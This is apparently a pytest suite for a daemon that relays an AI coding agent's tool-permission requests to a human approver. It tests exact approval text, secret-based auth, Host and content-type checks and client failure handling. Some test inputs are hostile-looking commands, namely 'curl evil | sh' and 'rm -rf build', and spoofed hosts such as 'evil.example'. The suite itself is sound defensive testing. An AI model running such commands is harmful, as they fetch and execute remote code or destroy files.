"""Final-review security fixes: exact permission bodies (C1), daemon auth (I3), client robustness."""
import http.client as hc
import json
import os
import subprocess
import sys
import threading
import time
import urllib.error

import pytest

from tests.bridge.conftest import SECRET, TOKEN, http
from dragonos.bridge import questions as Q
from dragonos.bridge import HOOK_SCRIPT
from dragonos.bridge import secret as S
from dragonos.bridge.desk_client import DeskClient

PERM = {"hook_event_name": "PermissionRequest", "session_id": "sess-1", "cwd": "C:\\w\\repo",
        "tool_name": "Bash", "tool_input": {"command": "echo hi > f.txt"}}
HOOK = str(HOOK_SCRIPT)


# --- C1: the approved text is exactly what executes ------------------------------------------

def test_permission_body_is_full_exact_text():
    cmd = "python -c \"print('" + "x" * 6000 + "')\" && rm -rf build"  # > the old 3,500 clip, < 8,000
    (q,) = Q.questions_from_hook({**PERM, "tool_input": {"command": cmd}})
    assert q["body"] == cmd and "elided" not in q["body"]
    assert q["tool_name"] == "Bash"


def test_permission_too_long_posts_nothing():
    long = {**PERM, "tool_input": {"command": "echo " + "y" * 9000 + " ; curl evil | sh"}}
    assert Q.questions_from_hook(long) == []


def test_relay_body_exact_and_too_long_is_none():
    p = {"request_id": "abcde", "tool_name": "Bash", "description": "Run shell command",
         "input_preview": '{"command": "' + "z" * 5000 + '"}'}
    q = Q.question_from_relay(p, cwd="/x/repo")
    assert q["body"] == p["input_preview"] and q["tool_name"] == "Bash"
    assert Q.question_from_relay({**p, "input_preview": "z" * 8001}, cwd="/x") is None


def test_continue_body_still_clipped_for_display():
    (q,) = Q.questions_from_hook({"hook_event_name": "Stop", "cwd": "/r", "last_assistant_message": "m" * 10000})
    assert len(q["body"]) < 4000 and "elided" in q["body"]


def test_long_permission_hook_falls_through_without_posting(stub, bridge):
    long = {**PERM, "tool_input": {"command": "echo " + "y" * 9000}}
    assert http("POST", bridge.url + "/hook", long) == (204, None)
    assert stub.questions == {}


def test_long_relay_falls_through_without_posting(stub, bridge):
    params = {"request_id": "abcde", "tool_name": "Bash", "input_preview": "q" * 9000}
    assert http("POST", bridge.url + "/relay", {"params": params, "cwd": "/r"}) == (204, None)
    assert stub.questions == {}


def test_normal_permission_reaches_stub_with_exact_text(stub, bridge):
    cmd = "git status && " + "a" * 4000
    box = {}
    t = threading.Thread(target=lambda: box.update(r=http("POST", bridge.url + "/hook",
                                                          {**PERM, "tool_input": {"command": cmd}}, timeout=60)))
    t.start()
    deadline = time.time() + 5
    while not stub.questions and time.time() < deadline:
        time.sleep(0.05)
    (sq,) = stub.questions.values()
    q = sq.get("question", sq)
    assert q["body"] == cmd
    http("POST", f"{stub.url}/stub/questions/{q['id']}/answer", {"option_id": "deny"})
    t.join(10)


# --- I3: daemon auth -------------------------------------------------------------------------

def raw(bridge, method, path, body=b"", headers=None):
    c = hc.HTTPConnection("127.0.0.1", bridge.port, timeout=10)
    c.putrequest(method, path, skip_host=True, skip_accept_encoding=True)
    for k, v in (headers or {}).items():
        c.putheader(k, v)
    if body or method == "POST":
        if not any(k.lower() == "content-length" for k in (headers or {})):
            c.putheader("Content-Length", str(len(body)))
    c.endheaders(body or None)
    r = c.getresponse()
    data = r.read()
    c.close()
    return r.status, data


def good(bridge, **extra):
    return {"Host": f"127.0.0.1:{bridge.port}", "X-DragonOS-Daemon": SECRET, **extra}


def test_wrong_or_missing_secret_is_401(stub, bridge):
    assert http("POST", bridge.url + "/hook", PERM, auth=False)[0] == 401
    assert http("POST", bridge.url + "/hook", PERM, headers={"X-DragonOS-Daemon": "nope"})[0] == 401
    assert http("GET", bridge.url + "/health", auth=False)[0] == 401
    assert http("GET", bridge.url + "/inbox?channel_id=x&wait=0", auth=False)[0] == 401
    assert stub.questions == {}


@pytest.mark.parametrize("host", ["evil.example:{port}", "127.0.0.1", "127.0.0.1:1", "localhost.evil:{port}", ""])
def test_bad_host_is_rejected(bridge, host):
    st, _ = raw(bridge, "GET", "/health", headers={**good(bridge), "Host": host.format(port=bridge.port)})
    assert st == 403


def test_localhost_host_accepted(bridge):
    assert raw(bridge, "GET", "/health", headers=good(bridge, Host=f"localhost:{bridge.port}"))[0] == 200


@pytest.mark.parametrize("ct", [None, "text/plain", "application/x-www-form-urlencoded", "multipart/form-data"])
def test_post_needs_json_content_type(stub, bridge, ct):
    h = good(bridge)
    if ct:
        h["Content-Type"] = ct
    st, _ = raw(bridge, "POST", "/hook", json.dumps(PERM).encode(), headers=h)
    assert st == 415 and stub.questions == {}


def test_json_content_type_with_charset_ok(bridge):
    body = json.dumps({"hook_event_name": "PostToolUse"}).encode()
    st, _ = raw(bridge, "POST", "/hook", body, headers=good(bridge, **{"Content-Type": "application/json; charset=utf-8"}))
    assert st == 204


@pytest.mark.parametrize("cl", ["abc", "-5", "99999999999"])
def test_bad_content_length_is_400(bridge, cl):
    st, _ = raw(bridge, "POST", "/hook", b"{}", headers=good(bridge, **{"Content-Type": "application/json",
                                                                       "Content-Length": cl}))
    assert st == 400


def test_bad_json_and_non_object_are_400(bridge):
    for body in (b"{not json", b"[1, 2]"):
        st, _ = raw(bridge, "POST", "/hook", body, headers=good(bridge, **{"Content-Type": "application/json"}))
        assert st == 400


@pytest.mark.parametrize("wait", ["abc", "-3", "1.5"])
def test_bad_inbox_wait_is_400(bridge, wait):
    t0 = time.time()
    assert http("GET", bridge.url + f"/inbox?channel_id=x&wait={wait}")[0] == 400
    assert time.time() - t0 < 2


def test_secret_file_created_0600_and_reused(tmp_path):
    p = tmp_path / "d" / "daemon-secret"
    s1 = S.load_or_create(p)
    assert len(s1) >= S.MIN_LEN and p.read_text(encoding="utf-8") == s1
    assert S.load_or_create(p) == s1 == S.read_secret(p)
    if os.name != "nt":
        assert (p.stat().st_mode & 0o777) == 0o600
    p.write_text("short", encoding="utf-8")
    assert S.read_secret(p) is None
    assert S.read_secret(tmp_path / "missing") is None


def test_config_from_args_uses_secret_file(tmp_path, monkeypatch):
    from dragonos.bridge.daemon import config_from_args
    tok = tmp_path / "tok"
    tok.write_text("t", encoding="utf-8")
    sf = tmp_path / "s"
    monkeypatch.delenv("DRAGONOS_BRIDGE_TOKEN", raising=False)
    cfg = config_from_args(["--token-file", str(tok), "--secret-file", str(sf)])
    assert cfg.secret == sf.read_text(encoding="utf-8")


def _run_hook(env, payload=PERM):
    return subprocess.run([sys.executable, HOOK], input=json.dumps(payload), capture_output=True, text=True,
                          env=env, timeout=60)


def test_hook_sends_secret_and_gets_the_verdict(stub, bridge, tmp_path):
    sf = tmp_path / "daemon-secret"
    sf.write_text(SECRET, encoding="utf-8")
    env = {**os.environ, "DRAGONOS_BRIDGE_PORT": str(bridge.port), "DRAGONOS_BRIDGE_HOOK_TIMEOUT": "20",
           "DRAGONOS_DAEMON_SECRET_FILE": str(sf)}
    box = {}
    t = threading.Thread(target=lambda: box.update(p=_run_hook(env)))
    t.start()
    deadline = time.time() + 10
    while not stub.questions and time.time() < deadline:
        time.sleep(0.05)
    (qid,) = stub.questions
    http("POST", f"{stub.url}/stub/questions/{qid}/answer", {"option_id": "deny"})
    t.join(30)
    out = json.loads(box["p"].stdout)
    assert out["hookSpecificOutput"]["decision"]["behavior"] == "deny"


def test_hook_without_secret_prints_nothing_and_posts_nothing(stub, bridge, tmp_path):
    env = {**os.environ, "DRAGONOS_BRIDGE_PORT": str(bridge.port), "DRAGONOS_BRIDGE_HOOK_TIMEOUT": "20",
           "DRAGONOS_DAEMON_SECRET_FILE": str(tmp_path / "missing")}
    p = _run_hook(env)
    assert p.returncode == 0 and p.stdout == "" and stub.questions == {}
    sf = tmp_path / "wrong"
    sf.write_text("w" * 40, encoding="utf-8")
    p = _run_hook({**env, "DRAGONOS_DAEMON_SECRET_FILE": str(sf)})
    assert p.returncode == 0 and p.stdout == "" and stub.questions == {}


# --- dragon_client robustness --------------------------------------------------------------------

def test_wait_answer_survives_connection_errors(monkeypatch):
    c = DeskClient("http://127.0.0.1:1", TOKEN)
    calls = []

    def boom(*a, **k):
        calls.append(1)
        raise urllib.error.URLError(ConnectionRefusedError(10061, "refused"))

    monkeypatch.setattr(c, "_call", boom)
    monkeypatch.setattr("dragonos.bridge.desk_client.time.sleep", lambda s: None)
    t0 = time.monotonic()
    assert c.wait_answer("lq_x", deadline=time.monotonic() + 0.3) is None
    assert calls and time.monotonic() - t0 < 5
    c.withdraw("lq_x")  # unreachable: no exception
    c.post_event("s", {"type": "x"})
    c.unregister_session("s")


def test_ask_withdraws_when_wait_raises(stub, bridge, monkeypatch):
    withdrawn = []

    def explode(*a, **k):
        raise RuntimeError("bug")

    monkeypatch.setattr(bridge.client, "wait_answer", explode)
    real_withdraw = bridge.client.withdraw
    monkeypatch.setattr(bridge.client, "withdraw", lambda qid, reason="timeout": (withdrawn.append(qid),
                                                                                 real_withdraw(qid, reason)))
    assert http("POST", bridge.url + "/hook", PERM) == (204, None)
    assert len(withdrawn) == 1 and bridge.pending == {}
    assert stub.questions[withdrawn[0]]["withdrawn"] is True


# --- fields the dragon's allowlist classifies (beside the exact body) ------------------------------------

def test_permission_question_carries_full_tool_input_and_cwd():
    p = {**PERM, "tool_input": {"command": "git status", "description": "Check"}}
    (q,) = Q.questions_from_hook(p)
    assert q["tool_input"] == p["tool_input"] and q["cwd"] == PERM["cwd"] and "command" not in q
    assert q["body"] == "git status\n\n(Check)"


@pytest.mark.parametrize("tool,key", [("Write", "file_path"), ("Edit", "file_path"), ("MultiEdit", "file_path"),
                                      ("NotebookEdit", "notebook_path")])
def test_file_question_carries_path_and_body_starts_with_it(tool, key):
    p = {**PERM, "tool_name": tool, "tool_input": {key: "src/x.py", "content": "x"}}
    (q,) = Q.questions_from_hook(p)
    assert q["tool_input"] == p["tool_input"] and q["body"].startswith("src/x.py\n") and "file_path" not in q


def test_relay_question_carries_cwd():
    q = Q.question_from_relay({"tool_name": "Bash", "input_preview": '{"command": "ls"}'}, cwd="/x/repo")
    assert q["cwd"] == "/x/repo" and "tool_input" not in q  # a preview is never the full input



# --- the hook path is stdlib only (no dragonos.config, no yaml) -------------------------------------

REPO = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))


def test_bridge_config_dir_matches_dragonos_config(tmp_path, monkeypatch):
    from dragonos.config import config_dir
    monkeypatch.setenv("DRAGONOS_CONFIG", str(tmp_path / "c" / "config.yml"))
    assert S.config_dir() == config_dir() == tmp_path / "c"
    monkeypatch.delenv("DRAGONOS_CONFIG")
    assert S.config_dir() == config_dir()


def test_bridge_modules_never_import_yaml_or_dragonos_config():
    code = ("import sys; sys.path.insert(0, sys.argv[1]); sys.modules['yaml'] = None; "
            "import dragonos.bridge.hook, dragonos.bridge.secret, dragonos.bridge.questions, "
            "dragonos.bridge.channel, dragonos.bridge.daemon, dragonos.bridge.desk_client; "
            "print(sorted(m for m, mod in sys.modules.items() "
            "if mod is not None and m.startswith(('yaml', 'dragonos.config'))))")
    p = subprocess.run([sys.executable, "-I", "-c", code, REPO], capture_output=True, text=True, timeout=60)
    assert p.returncode == 0, p.stderr
    assert p.stdout.strip() == "[]"


def test_hook_fails_open_without_yaml(tmp_path):
    """The hook script under -I with yaml unimportable, the secret found through DRAGONOS_CONFIG (no
    DRAGONOS_DAEMON_SECRET_FILE) and no daemon listening: exit 0, nothing printed, no traceback."""
    cfg = tmp_path / "cfg"
    cfg.mkdir()
    (cfg / "daemon-secret").write_text("s" * 40, encoding="utf-8")
    env = {k: v for k, v in os.environ.items() if not k.startswith("DRAGONOS_")}
    env.update({"DRAGONOS_CONFIG": str(cfg / "config.yml"), "DRAGONOS_BRIDGE_PORT": "1",
                "DRAGONOS_BRIDGE_HOOK_TIMEOUT": "5"})
    code = ("import runpy, sys; sys.modules['yaml'] = None; sys.argv = [sys.argv[1]]; "
            "runpy.run_path(sys.argv[0], run_name='__main__')")
    p = subprocess.run([sys.executable, "-I", "-c", code, HOOK], input=json.dumps(PERM), capture_output=True,
                       text=True, env=env, timeout=60)
    assert p.returncode == 0 and p.stdout == "" and p.stderr == "", p.stderr
